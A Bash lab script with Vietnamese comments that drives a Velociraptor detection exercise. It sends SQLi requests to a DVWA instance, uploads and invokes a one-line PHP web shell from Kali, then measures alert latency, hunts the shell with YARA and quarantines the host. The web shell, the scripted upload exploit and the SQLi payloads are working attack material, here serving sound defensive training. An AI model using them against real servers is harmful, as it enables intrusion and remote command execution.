#!/usr/bin/env bash
# Phase 8 (buổi 2) - KB3c + KB4: cảnh báo từ log Apache và auditd, YARA + LogHunter trên Linux,
# cách ly Linux. Kali (WAN) là máy tấn công, vào DVWA qua DNAT WAN:80 -> WEB01. Kết quả ghi
# evidence/KB4/ (KB3c ghi evidence/KB3/linux.csv). Chạy trên WSL khi buổi 2 đã bật (FW01, VR-SRV,
# WEB01, DB01, Kali).
#   ./t81_kb4.sh prep                 T8.1: bật ApacheEvents + WebShellExec cho Linux-Web, kiểm auditd
#   ./t81_kb4.sh kb3c [IP_KALI]       T8.2: 10 request SQLi mang T0 từ Kali, đo Tc - T0
#   ./t81_kb4.sh attack [IP_KALI]     T8.3: tạo + upload + gọi web shell, thu ba cảnh báo Discord
#   ./t81_kb4.sh hunt                 T8.4: hunt YARA /var/www/** mọi máy Linux, upload web shell
#   ./t81_kb4.sh loghunt [IP_KALI]    T8.5: Linux.Sys.LogHunter theo IP Kali trên WEB01
#   ./t81_kb4.sh react                T8.6: cách ly WEB01, kiểm từ WAN (200->000->200), gỡ cách ly
#   ./t81_kb4.sh check [IP_KALI]      V8.1-V8.3: request thường không bắt nhầm, đường cũ còn chạy
#   ./t81_kb4.sh cleanup              xoá web shell trên WEB01 (chạy SAU KB5), gỡ monitoring Linux-Web
# Thứ tự: prep -> kb3c -> attack -> hunt -> loghunt -> react -> check. KB5 cần web shell nên đừng
# cleanup trước khi xong Phase 9.
set -euo pipefail
. "$(dirname "$0")/lib.sh"

OUT="$PROJECT_DIR/evidence/KB4"; mkdir -p "$OUT"
KB3OUT="$PROJECT_DIR/evidence/KB3"; mkdir -p "$KB3OUT"
STAMP=$(date +%Y%m%d-%H%M%S)
APACHE=Custom.Velolab.Linux.ApacheEvents
EXEC=Custom.Velolab.Linux.WebShellExec
DISCORD=Custom.Velolab.Alert.Discord
QUAR=Linux.Remediation.Quarantine
WEB01=$(client_of web01); [ -n "$WEB01" ] || die "Chưa thấy client web01 (bật WEB01, kiểm ./t71_linux.sh check)"
DB01C=$(client_of db01) || true
KALI=""
# chuỗi đánh dấu trong web shell để YARA bắt
WEBSHELL='<?php /* VELOLAB-WEBSHELL */ system($_GET["c"]); ?>'
YARA_RULE='rule Velolab_PHP_WebShell { strings: $m = "VELOLAB-WEBSHELL" $s1 = "system($_GET" $s2 = "shell_exec(" $s3 = "passthru(" condition: $m or any of ($s*) }'

srv_now() { vql "SELECT now() AS N FROM scope()" | tr -dc 0-9; }
flow_hunt_of() { sed -n 's/.*"H":"\([^"]*\)".*/\1/p'; }

kali_set() {
    KALI="${1:-$(kali_ip)}"
    [[ "$KALI" =~ ^[0-9]+(\.[0-9]+){3}$ ]] || die "IP Kali không hợp lệ: '$KALI'"
    export KALI_IP="$KALI"
    say "Kali (tấn công web): $KALI; DVWA vào qua http://$FW01_WAN_IP/dvwa/ (DNAT WAN:80)"
    ssh_kali true 2>/dev/null || die "Chưa SSH được tới $KALI_USER@$KALI bằng khoá lab. Cài một lần: ssh-copy-id -i $LAB_KEY.pub $KALI_USER@$KALI"
}

# Alert.Discord phải đang bật, LatencyLog phải tắt (đo độ trễ không chen vào đường cảnh báo)
need_alert_on() {
    local m; m=$(vql "SELECT get_server_monitoring().artifacts AS A FROM scope()")
    grep -q "\"$DISCORD\"" <<<"$m" || die "$DISCORD chưa bật trên server monitoring (chạy ./t16_discord.sh)"
    grep -q '"Custom.Velolab.LatencyLog"' <<<"$m" && die "LatencyLog còn bật: chạy ./t31_kb3.sh restore trước" || true
}

# Gỡ rồi bật lại Alert.Discord để watch_monitoring của nó re-subscribe các artifact CLIENT_EVENT
# vừa bật (ApacheEvents/WebShellExec); không làm thì hàng có trong source nhưng không tới Discord.
cut_queue() {
    say "cut_queue: rm+add $DISCORD để re-subscribe watch_monitoring"
    vql "SELECT rm_server_monitoring(artifact='$DISCORD') FROM scope()" >/dev/null
    sleep 5
    vql "SELECT add_server_monitoring(artifact='$DISCORD') FROM scope()" >/dev/null
    sleep 8
}

# các artifact đang bật dưới label Linux-Web
linux_web_specs() {
    vql "SELECT _value.label AS Label, _value.artifacts.specs AS Specs
         FROM foreach(row=get_client_monitoring().label_events) WHERE Label = 'Linux-Web'"
}

# $1 client id, $2 artifact, $3 env dict(...): thu một flow, in state rồi các hàng
collect_rows() {
    local cid="$1" art="$2" env="$3" f st
    f=$(vql "SELECT collect_client(client_id='$cid', artifacts='$art', env=$env).flow_id AS F FROM scope()" | flow_of)
    st=$(wait_flow "$cid" "$f" 300)
    echo "# $art trên $cid, flow $f, $st"
    vql "SELECT * FROM source(client_id='$cid', flow_id='$f', artifact='$art')"
    echo "$f" > "$OUT/.last_flow"
}

# $1 giây bắt đầu: các hàng cảnh báo của WEB01 (và DB01) ở Alert.Discord kể từ đó (CSV)
discord_rows() {
    VQL_FORMAT=csv vql "SELECT Src, Level, What, T0, T1, Tc, T2, T3, HttpStatus, ClientId
        FROM source(artifact='$DISCORD', start_time=$1, end_time=now() + 120)
        WHERE ClientId = '$WEB01' ${DB01C:+OR ClientId = '$DB01C'}"
}
# $1 giây bắt đầu, $2 Src cần, $3 tối đa giây: chờ hàng Discord Src đó, in số hàng
wait_discord() {
    local n=0 i
    for i in $(seq $(( $3 / 10 ))); do
        n=$(vql "SELECT _ts FROM source(artifact='$DISCORD', start_time=$1, end_time=now() + 120)
                 WHERE Src = '$2' AND ClientId = '$WEB01'" | grep -c . || true)
        [ "$n" -gt 0 ] && { sleep 10; break; }
        sleep 10
    done
    vql "SELECT _ts FROM source(artifact='$DISCORD', start_time=$1, end_time=now() + 120)
         WHERE Src = '$2' AND ClientId = '$WEB01'" | grep -c . || true
}

# ---- DVWA qua curl trên Kali: login (low), upload web shell, trả đường dẫn đã lưu ----
# chạy toàn bộ trên Kali để access.log mang IP nguồn là Kali (DNAT giữ IP nguồn, T7.4)
kali_upload_webshell() {
    local base="http://$FW01_WAN_IP/dvwa"
    ssh_kali "bash -s" <<KSH
set -e
BASE='$base'
CJ=\$(mktemp)
tok() { grep -o "user_token' *value='[0-9a-f]*" "\$1" | head -1 | sed "s/.*value='//"; }
printf '%s\n' '$WEBSHELL' > /tmp/avatar.php
echo "# web shell trên Kali:"; ls -l /tmp/avatar.php
# đăng nhập admin/password
curl -s -c "\$CJ" "\$BASE/login.php" -o /tmp/l.html
T=\$(tok /tmp/l.html)
curl -s -b "\$CJ" -c "\$CJ" -o /dev/null -d username=admin -d password=password -d Login=Login --data-urlencode "user_token=\$T" "\$BASE/login.php"
# đặt security = low (để upload .php được)
curl -s -b "\$CJ" -c "\$CJ" "\$BASE/security.php" -o /tmp/s.html
T=\$(tok /tmp/s.html)
curl -s -b "\$CJ" -c "\$CJ" -o /dev/null -d security=low -d seclev_submit=Submit --data-urlencode "user_token=\$T" "\$BASE/security.php"
# upload
curl -s -b "\$CJ" -c "\$CJ" "\$BASE/vulnerabilities/upload/" -o /tmp/u.html
T=\$(tok /tmp/u.html)
curl -s -b "\$CJ" -c "\$CJ" -F "MAX_FILE_SIZE=100000" -F "uploaded=@/tmp/avatar.php" -F "Upload=Upload" -F "user_token=\$T" "\$BASE/vulnerabilities/upload/" -o /tmp/up.html
echo "# dòng kết quả upload (DVWA in đường dẫn đã lưu):"
grep -oiE 'succesfully uploaded|uploads/[^< ]+\.php|file (type|not) [^<]*|not allowed' /tmp/up.html | sort -u || echo '(không khớp dòng nào — đọc /tmp/up.html trên Kali)'
rm -f "\$CJ"
KSH
}

case "${1:-}" in
    prep)
        need_alert_on
        # WebShellExec đọc execve qua audit(). auditd daemon chiếm socket netlink unicast và ghi
        # /var/log/audit nên tắt+mask nó để Velociraptor độc quyền đọc audit (giữ gói cho binary
        # auditctl). Xem design.md §4.4.
        say "T8.1: tắt+mask auditd trên WEB01 (Velociraptor tự quản audit)"
        ssh_lab web01 "sudo systemctl disable --now auditd 2>/dev/null; sudo systemctl mask auditd 2>/dev/null; systemctl is-active auditd || true" | tee "$OUT/T8.1-auditd-off-$STAMP.txt"
        say "Bật $APACHE và $EXEC cho Linux-Web"
        for a in "$APACHE" "$EXEC"; do
            vql "SELECT rm_client_monitoring(artifact='$a', label='Linux-Web') FROM scope()" >/dev/null 2>&1 || true
        done
        vql "SELECT add_client_monitoring(artifact='$APACHE', label='Linux-Web') FROM scope()" >/dev/null
        vql "SELECT add_client_monitoring(artifact='$EXEC', label='Linux-Web') FROM scope()" >/dev/null
        s=$(linux_web_specs); echo "$s" | tee "$OUT/T8.1-event-table-$STAMP.txt"
        grep -q "\"artifact\":\"$APACHE\"" <<<"$s" || die "Linux-Web chưa có $APACHE"
        grep -q "\"artifact\":\"$EXEC\"" <<<"$s" || die "Linux-Web chưa có $EXEC"
        ok "Event table Linux-Web có ApacheEvents + WebShellExec"
        # Khởi động lại client để nó nạp event table mới và bật audit() fresh (cài lại luật procmon)
        say "Khởi động lại velociraptor_client trên WEB01 để nạp event table + audit() fresh"
        ssh_lab web01 "sudo auditctl -D >/dev/null 2>&1; sudo systemctl restart velociraptor_client; sleep 2; systemctl is-active velociraptor_client"
        say "Chờ WEB01 nhận event table và artifact cài luật auditd (tối đa 120 giây)"
        rules=""
        for i in $(seq 12); do
            rules=$(ssh_lab web01 "sudo auditctl -l 2>/dev/null" || true)
            grep -q 'execve' <<<"$rules" && grep -q 'procmon' <<<"$rules" && break
            sleep 10
        done
        { echo "# sudo auditctl -l trên WEB01 ($(date -Is))"; echo "$rules"; } | tee "$OUT/T8.1-auditctl-$STAMP.txt"
        grep -q 'execve' <<<"$rules" && grep -q 'procmon' <<<"$rules" \
            && ok "auditd có luật -S execve -k procmon (WebShellExec sẽ bắt được)" \
            || warn "auditctl chưa có execve/procmon sau 120s: WebShellExec sẽ im lặng. Kiểm quyền EXECVE, log monitoring trên GUI"
        cut_queue   # để Alert.Discord re-subscribe watch_monitoring(ApacheEvents, WebShellExec)
        ok "T8.1 xong. Chạy tiếp: ./t81_kb4.sh kb3c / attack"
        ;;

    kb3c)
        kali_set "${2:-}"
        need_alert_on
        say "T8.2 (KB3c): đo lệch đồng hồ Kali vs server rồi gửi 10 request SQLi mang T0"
        skew_s=$(srv_now); skew_k=$(ssh_kali 'date +%s')
        off=$(( skew_k - skew_s ))
        say "Kali epoch=$skew_k, server epoch=$skew_s, lệch Kali-server = ${off}s (dùng để hiệu chỉnh Tc-T0)"
        start=$(srv_now)
        say "Gửi 10 request union+select mang KB3C-<i>-<T0> (mỗi request là một dòng access.log khớp luật SQLi)"
        ssh_kali "bash -s" <<KSH | tee "$OUT/T8.2-requests-$STAMP.txt"
set -e
for i in \$(seq 1 10); do
  T0=\$(date +%s)
  curl -s -o /dev/null -G "http://$FW01_WAN_IP/dvwa/" --data-urlencode "kb3c=\$i union select KB3C-\$i-\$T0" -w "req \$i T0=\$T0 http=%{http_code}\n"
  sleep 1
done
KSH
        say "Chờ 10 hàng ApacheEvents SQLi mang KB3C (tối đa 120 giây)"
        n=0
        for i in $(seq 12); do
            n=$(vql "SELECT Tc FROM source(artifact='$APACHE', client_id='$WEB01', start_time=$start, end_time=now()+120)
                     WHERE Tag = 'SQLi' AND Request =~ 'KB3C-'" | grep -c . || true)
            [ "${n:-0}" -ge 10 ] && break
            sleep 10
        done
        say "Có $n hàng ApacheEvents SQLi mang KB3C"
        # lấy T0 từ Request, Tc là now() lúc luật bắn; tính độ trễ Tc-T0 (và bản hiệu chỉnh)
        {
            VQL_FORMAT=csv vql "LET rows = SELECT Request, Tc,
                     parse_string_with_regex(string=Request, regex='KB3C-([0-9]+)-([0-9]+)').g1 AS Seq,
                     atoi(string=parse_string_with_regex(string=Request, regex='KB3C-([0-9]+)-([0-9]+)').g2) AS T0,
                     LogTime, timestamp(string=LogTime).Unix AS LogParsed
                   FROM source(artifact='$APACHE', client_id='$WEB01', start_time=$start, end_time=now()+120)
                   WHERE Tag = 'SQLi' AND Request =~ 'KB3C-'
                 SELECT Seq AS i, T0 AS T0_kali, Tc AS Tc_server, Tc - T0 AS Latency_raw,
                        Tc - (T0 - $off) AS Latency_corr, LogTime,
                        if(condition=LogParsed, then='yes', else='no') AS LogTimeParsed
                 FROM rows ORDER BY i"
        } | tee "$KB3OUT/linux.csv"
        echo "# lệch đồng hồ Kali-server = ${off}s; Latency_corr = Tc - (T0 - off)" >> "$KB3OUT/linux.csv"
        [ "${n:-0}" -ge 10 ] && ok "KB3c: 10 hàng -> $KB3OUT/linux.csv" || warn "Chỉ $n/10 hàng sau 120s: xem $KB3OUT/linux.csv"
        ;;

    attack)
        kali_set "${2:-}"
        need_alert_on
        say "T8.3 (KB4 bước 1-3): tạo, upload, gọi web shell trên DVWA"
        start=$(srv_now); T0=$(ssh_kali 'date +%s')
        echo "$T0" > "$OUT/.kb4_t0"
        say "Bước 1-2: tạo web shell trên Kali rồi upload qua trang upload của DVWA (T0=$T0)"
        kali_upload_webshell | tee "$OUT/T8.3-upload-$STAMP.txt"
        say "Xác nhận file đã nằm trên WEB01 (kết luận từ WEB01, không từ trang trả về)"
        ls_out=$(ssh_lab web01 "ls -l /var/www/html/dvwa/hackable/uploads/avatar.php 2>&1" || true)
        echo "$ls_out" | tee -a "$OUT/T8.3-upload-$STAMP.txt"
        grep -q 'avatar.php' <<<"$ls_out" && ! grep -qi 'No such' <<<"$ls_out" \
            && ok "avatar.php có trên WEB01: $ls_out" || die "Chưa thấy avatar.php trên WEB01 (upload hỏng, xem $OUT/T8.3-upload-$STAMP.txt)"
        say "Bước 3: gọi web shell ?c=id từ Kali"
        shell_out=$(ssh_kali "curl -s -G 'http://$FW01_WAN_IP/dvwa/hackable/uploads/avatar.php' --data-urlencode 'c=id'" || true)
        { echo "# web shell trả về (?c=id):"; echo "$shell_out"; } | tee -a "$OUT/T8.3-upload-$STAMP.txt"
        grep -q 'www-data' <<<"$shell_out" && ok "Web shell chạy lệnh: $shell_out" || warn "?c=id không trả www-data: $shell_out"
        say "Chờ cảnh báo Upload, WebShellCall (Apache nhanh) và WebShellExec tới Discord"
        warn "WebShellExec đi qua audit() rồi client gom lô ~90s mới gửi lên server, nên tới chậm hơn Apache"
        wait_discord "$start" Apache 180 >/dev/null
        nexec=$(wait_discord "$start" WebShellExec 200)
        {
            echo "# start=$start (giờ server), T0=$T0 (giờ Kali), Kali=$KALI, client WEB01=$WEB01"
            echo "# hàng Alert.Discord của WEB01"; discord_rows "$start"
            echo "# hàng ApacheEvents thô (Upload, WebShellCall)"
            VQL_FORMAT=csv vql "SELECT Tag, SrcIP, Method, Request, Status, Tc
                FROM source(artifact='$APACHE', client_id='$WEB01', start_time=$start, end_time=now()+120)
                WHERE Tag = 'Upload' OR Tag = 'WebShellCall'"
            echo "# hàng WebShellExec thô (auditd)"
            VQL_FORMAT=csv vql "SELECT User, Exe, CmdLine, Tc
                FROM source(artifact='$EXEC', client_id='$WEB01', start_time=$start, end_time=now()+120)"
        } | tee "$OUT/T8.3-ketqua-$STAMP.txt"
        [ "${nexec:-0}" -gt 0 ] && ok "Có $nexec cảnh báo WebShellExec -> $OUT/T8.3-ketqua-$STAMP.txt" \
            || warn "Chưa có WebShellExec: kiểm auditctl -l trên WEB01 (nhánh hỏng KB4)"
        ;;

    hunt)
        say "T8.4 (KB4 bước 4-5): hunt YARA /var/www/** trên mọi máy Linux, upload file khớp"
        t0=$(srv_now)
        h=$(vql "SELECT hunt(description='KB4 - PHP web shell', artifacts=['Generic.Detection.Yara.Glob'],
               spec=dict(\`Generic.Detection.Yara.Glob\`=dict(PathGlob='/var/www/**', YaraRule='''$YARA_RULE''', UploadHits='Y')),
               os='linux', expires=now() + 3600).HuntId AS H FROM scope()" | flow_hunt_of)
        [ -n "$h" ] || die "Không tạo được hunt YARA"
        say "Hunt $h, chờ 2 máy Linux xong (tối đa 10 phút)"
        n=0
        for i in $(seq 60); do
            n=$(vql "SELECT stats.total_finished_clients AS N FROM hunts(hunt_id='$h')" | tr -dc 0-9)
            [ "${n:-0}" -ge 2 ] && break
            sleep 10
        done
        dur=$(( $(srv_now) - t0 ))
        {
            echo "# hunt $h, $n/2 máy xong, ~${dur}s"
            echo "# hàng khớp mỗi máy (chỉ WEB01 có avatar.php, DB01 không có)"
            VQL_FORMAT=csv vql "SELECT Fqdn, OSPath, Rule, Size FROM hunt_results(hunt_id='$h', artifact='Generic.Detection.Yara.Glob')"
            echo "# số hàng mỗi máy"
            vql "SELECT Fqdn, count() AS Rows FROM hunt_results(hunt_id='$h', artifact='Generic.Detection.Yara.Glob') GROUP BY Fqdn"
        } | tee "$OUT/T8.4-yara-$STAMP.txt"
        # file upload về server: đọc qua flow của WEB01 trong hunt
        fid=$(vql "SELECT Flow.session_id AS F FROM hunt_flows(hunt_id='$h')
                   WHERE Flow.client_id = '$WEB01'" | flow_of)
        if [ -n "$fid" ]; then
            echo "# file web shell đã upload về server (flow $fid của WEB01)" | tee -a "$OUT/T8.4-yara-$STAMP.txt"
            VQL_FORMAT=csv vql "SELECT client_path, file_size, uploaded_size FROM uploads(client_id='$WEB01', flow_id='$fid')
                WHERE client_path =~ 'avatar.php'" | tee -a "$OUT/T8.4-yara-$STAMP.txt"
        fi
        grep -q 'avatar.php' "$OUT/T8.4-yara-$STAMP.txt" && ok "Hunt YARA bắt avatar.php trên WEB01 (~${dur}s)" \
            || warn "Hunt không thấy avatar.php: web shell đã upload chưa? xem $OUT/T8.4-yara-$STAMP.txt"
        ;;

    loghunt)
        kali_set "${2:-}"
        say "T8.5 (KB4 bước 5): Linux.Sys.LogHunter trên WEB01, SearchRegex = IP Kali ($KALI)"
        collect_rows "$WEB01" Linux.Sys.LogHunter "dict(SearchRegex='$KALI', TargetFiles='/var/log/apache2/*')" \
            | tee "$OUT/T8.5-loghunter-$STAMP.txt"
        grep -q "$KALI" "$OUT/T8.5-loghunter-$STAMP.txt" && ok "LogHunter trả dòng access.log mang IP Kali" \
            || warn "Không thấy dòng mang $KALI: xem $OUT/T8.5-loghunter-$STAMP.txt"
        ;;

    react)
        F="$OUT/T8.6-quarantine-$STAMP.txt"
        URL="http://$FW01_WAN_IP/dvwa/login.php"   # login.php trả 200 (root /dvwa/ trả 302)
        wan_code() { curl -s -o /dev/null -w '%{http_code}' --max-time 8 "$URL" 2>/dev/null || true; }
        say "T8.6 (KB4 bước 6): cách ly WEB01, kiểm từ WAN, gỡ cách ly"
        code0=$(wan_code)
        { echo "# trước cách ly: curl $URL = $code0"; } | tee "$F"
        [ "$code0" = 200 ] || warn "Trước cách ly đã không 200 ($code0): DVWA/DNAT có vấn đề"
        say "Cách ly WEB01 ($QUAR)"
        collect_rows "$WEB01" "$QUAR" 'dict()' | tee -a "$F"
        # Từ đây tới lúc gỡ cách ly: KHÔNG để lệnh nào làm abort (cách ly chặn cả SSH vào WEB01 nên
        # ssh_lab web01 sẽ treo/timeout — pipefail+set -e sẽ thoát sớm và bỏ RemovePolicy, để máy kẹt).
        set +e
        sleep 20
        code1=$(wan_code)
        { echo "# trong cách ly: curl = $code1 (000/hết giờ là đúng — WAN bị cắt)"
          echo "# WEB01 vẫn online với VR-SRV (Ago<0 hoặc nhỏ = vừa thấy):"
          sleep 40
          vql "SELECT os_info.hostname AS Host, now() - last_seen_at/1000000 AS Ago FROM clients() WHERE client_id='$WEB01'"
          echo "# SSH từ FW01 vào WEB01 lúc cách ly (mong đợi KHÔNG vào được — cách ly chặn cả 22):"
          ssh -F "$SSH_CFG" -o ConnectTimeout=8 -o BatchMode=yes web01 "echo ssh-vao-duoc" 2>&1 | tail -1 || echo "ssh bị chặn/timeout (đúng: WEB01 chỉ còn nói chuyện với VR-SRV:8000)"
        } | tee -a "$F"
        say "Gỡ cách ly (RemovePolicy=Y)"
        rf=$(vql "SELECT collect_client(client_id='$WEB01', artifacts='$QUAR', env=dict(RemovePolicy='Y')).flow_id AS F FROM scope()" | flow_of)
        rst=$(wait_flow "$WEB01" "$rf" 180)
        { echo "# RemovePolicy flow $rf, $rst"
          vql "SELECT * FROM source(client_id='$WEB01', flow_id='$rf', artifact='$QUAR')" | tail -2; } | tee -a "$F"
        vql "SELECT label(client_id='$WEB01', labels=['Quarantine'], op='remove') AS R FROM scope()" >/dev/null 2>&1
        sleep 15
        code2=$(wan_code)
        set -e
        { echo "# sau khi gỡ: curl = $code2"
          echo "# tóm tắt WAN: $code0 -> $code1 -> $code2"; } | tee -a "$F"
        { [ "$code0" = 200 ] && [ "$code1" = 000 ] && [ "$code2" = 200 ]; } \
            && ok "200 -> 000 -> 200 (cách ly cắt web, gỡ xong phục vụ lại)" \
            || warn "Chuỗi $code0->$code1->$code2 không như mong đợi 200->000->200, xem $F"
        ;;

    check)
        kali_set "${2:-}"
        F="$OUT/V8-check-$STAMP.txt"
        say "V8.2: request thường (không giống tấn công) không sinh hàng ApacheEvents"
        start=$(srv_now)
        ssh_kali "curl -s -o /dev/null -w 'login.php http=%{http_code}\n' 'http://$FW01_WAN_IP/dvwa/login.php'" | tee "$F"
        sleep 8
        nnorm=$(vql "SELECT Tc FROM source(artifact='$APACHE', client_id='$WEB01', start_time=$start, end_time=now()+60)
                     WHERE Request =~ 'login.php' AND NOT Request =~ 'union|select|\\.php\\?'" | grep -c . || true)
        echo "# số hàng ApacheEvents khớp request login.php thường = $nnorm (mong đợi 0)" | tee -a "$F"
        [ "${nnorm:-0}" = 0 ] && ok "V8.2: request thường không bị bắt nhầm" || warn "V8.2: có $nnorm hàng bắt nhầm, xem luật ApacheEvents"
        say "V8.3: đường Windows (KB2/KB3) — buổi 2 không bật Windows"
        won=$(vql "SELECT os_info.hostname AS H, now() - last_seen_at/1000000 < 300 AS On FROM clients() WHERE os_info.system='windows'" | grep -c '"On":true' || true)
        if [ "${won:-0}" -gt 0 ]; then
            ok "V8.3: $won máy Windows online — đường cũ còn chạy"
        else
            echo "V8.3: không máy Windows nào online — ghi 'chưa kiểm ở buổi 2', kiểm lại ở buổi 3 (Phase 10)" | tee -a "$F"
        fi
        ;;

    cleanup)
        say "Dọn KB4: xoá web shell trên WEB01, gỡ ApacheEvents + WebShellExec khỏi Linux-Web"
        warn "Chỉ chạy SAU khi Phase 9 (KB5) đã dùng xong web shell"
        { ssh_lab web01 "sudo rm -f /var/www/html/dvwa/hackable/uploads/avatar.php; ls -l /var/www/html/dvwa/hackable/uploads/ 2>&1"
          for a in "$APACHE" "$EXEC"; do
              vql "SELECT rm_client_monitoring(artifact='$a', label='Linux-Web') FROM scope()"
          done
          linux_web_specs; } | tee "$OUT/cleanup-$STAMP.txt"
        ;;

    *) sed -n '2,20p' "$0"; exit 2 ;;
esac
